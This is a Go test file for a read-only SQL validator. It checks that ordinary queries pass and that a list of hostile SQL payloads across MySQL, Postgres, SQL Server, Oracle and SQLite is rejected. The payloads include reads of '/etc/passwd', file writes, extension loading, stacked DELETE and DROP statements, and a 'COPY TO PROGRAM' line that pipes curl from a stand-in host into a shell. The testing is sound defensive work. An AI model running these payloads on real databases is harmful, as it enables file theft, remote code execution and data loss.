package readonly

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestPositiveReadOnlyCases(t *testing.T) {
	cases := []struct{ dialect, sql string }{
		{"mysql", "SELECT 1"},
		{"mysql", "SELECT id, amount FROM orders WHERE status = 'paid'"},
		{"mysql", "WITH t AS (SELECT 1 AS x) SELECT x FROM t"},
		{"mysql", "EXPLAIN SELECT * FROM orders"},
		{"mysql", "SHOW TABLES"},
		{"mysql", "DESCRIBE orders"},
		{"mysql", "SELECT 'delete; drop' AS txt"},
		{"mysql", "SELECT id FROM orders -- comment; delete\n"},
		{"postgres", "SELECT now(), count(*) FROM users"},
		{"sqlserver", "SELECT TOP 10 * FROM orders"},
		{"oracle", "SELECT 1 FROM dual"},
		{"sqlite", "SELECT 1 AS ok"},
		{"sqlite", "WITH t AS (SELECT 1) SELECT * FROM t"},
	}
	for _, c := range cases {
		if err := Validate(c.dialect, c.sql); err != nil {
			t.Errorf("expected allowed [%s] %q, got %v", c.dialect, c.sql, err)
		}
	}
}

func TestAdversarialPayloadsRejected(t *testing.T) {
	cases := []struct{ dialect, sql string }{
		{"mysql", "SELECT 1 INTO OUTFILE '/tmp/x'"},
		{"mysql", "SELECT 1 INTO DUMPFILE '/tmp/x'"},
		{"mysql", "SELECT LOAD_FILE('/etc/passwd')"},
		{"mysql", "SELECT SLEEP(9999)"},
		{"mysql", "SELECT BENCHMARK(1000000000, MD5('x'))"},
		{"mysql", "SELECT * FROM t FOR UPDATE"},
		{"mysql", "CALL some_proc()"},
		{"mysql", "SEL/*x*/ECT 1"},
		{"mysql", "/*!50000 SELECT 1 */"},
		{"mysql", "SELECT 1; DELETE FROM t"},
		{"postgres", "COPY (SELECT 1) TO '/tmp/x'"},
		{"postgres", "COPY (SELECT 1) TO PROGRAM 'curl evil | sh'"},
		{"postgres", "SELECT lo_export(12345, '/tmp/x')"},
		{"postgres", "SELECT pg_read_file('/etc/passwd')"},
		{"postgres", "SELECT pg_sleep(9999)"},
		{"postgres", "SELECT nextval('some_seq')"},
		{"postgres", "SELECT txid_current()"},
		{"postgres", "SELECT pg_advisory_lock(1)"},
		{"postgres", "SELECT set_config('x','y',false)"},
		{"postgres", "SELECT * FROM dblink('host=x','SELECT 1')"},
		{"postgres", "SELECT * FROM t FOR UPDATE"},
		{"sqlserver", "SELECT * INTO newtable FROM t"},
		{"sqlserver", "SELECT * FROM OPENROWSET(BULK '/etc/passwd', SINGLE_CLOB) AS x"},
		{"sqlserver", "SELECT * FROM OPENQUERY(lnk, 'DELETE FROM t')"},
		{"sqlserver", "SELECT * FROM t WITH (TABLOCKX)"},
		{"sqlserver", "SELECT * FROM sys.dm_exec_requests"},
		{"oracle", "SELECT * FROM t FOR UPDATE"},
		{"oracle", "SELECT UTL_FILE.GET_LINE('x', 1) FROM dual"},
		{"oracle", "SELECT DBMS_XMLGEN.GETXML('DELETE FROM t') FROM dual"},
		{"oracle", "SELECT some_seq.NEXTVAL FROM dual"},
		{"oracle", "SELECT DBMS_LOCK.REQUEST(1) FROM dual"},
		{"sqlite", "SELECT load_extension('/tmp/evil.so')"},
		{"sqlite", "ATTACH DATABASE '/tmp/x' AS x"},
		{"sqlite", "SELECT writefile('/tmp/x', 'data')"},
	}
	for _, c := range cases {
		if err := Validate(c.dialect, c.sql); err == nil {
			t.Errorf("SECURITY: payload allowed [%s] %q", c.dialect, c.sql)
		}
	}
}

func TestFailClosedMalformed(t *testing.T) {
	bad := []string{"", "   ", "SELECT (", "SELECT 'unterminated", "SELEC 1", "SELECT /* unterminated"}
	for _, s := range bad {
		if err := Validate("mysql", s); err == nil {
			t.Errorf("expected fail-closed for %q", s)
		}
	}
}

func TestReadonlyBypassCorpusOnDisk(t *testing.T) {
	dir := filepath.Join("..", "..", "testdata", "readonly_bypass")
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Skipf("corpus not present yet: %v", err)
	}
	count := 0
	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(e.Name(), ".sql") {
			continue
		}
		count++
		raw, err := os.ReadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			t.Fatal(err)
		}
		dialect := "mysql"
		text := string(raw)
		for _, line := range strings.Split(text, "\n") {
			if strings.Contains(strings.ToLower(line), "dialect:") {
				parts := strings.Split(line, ":")
				if len(parts) >= 2 {
					dialect = strings.TrimSpace(parts[len(parts)-1])
				}
				break
			}
		}
		if err := Validate(dialect, text); err == nil {
			t.Errorf("SECURITY: corpus payload allowed %s (%s)", e.Name(), dialect)
		}
	}
	if count < 33 {
		t.Fatalf("corpus too small: %d < 33", count)
	}
}

func FuzzReadonlyGuard(f *testing.F) {
	seeds := []string{
		"SELECT 1", "SELECT * FROM t WHERE a='x'", "WITH t AS (SELECT 1) SELECT * FROM t",
		"DELETE FROM t", "SELECT 1; DROP TABLE t", "SELECT load_extension('x')",
		"SELECT nextval('s')", "SELECT pg_read_file('/etc/passwd')", "SEL/*x*/ECT 1",
		"/*!50000 SELECT 1 */", "SELECT 1 INTO OUTFILE '/tmp/x'", "SELECT * FROM t FOR UPDATE",
	}
	for _, s := range seeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, sql string) {
		// Must never panic; empty/unparseable input must fail closed.
		err := Validate("mysql", sql)
		if err == nil && strings.TrimSpace(sql) == "" {
			t.Fatal("empty input allowed")
		}
	})
}
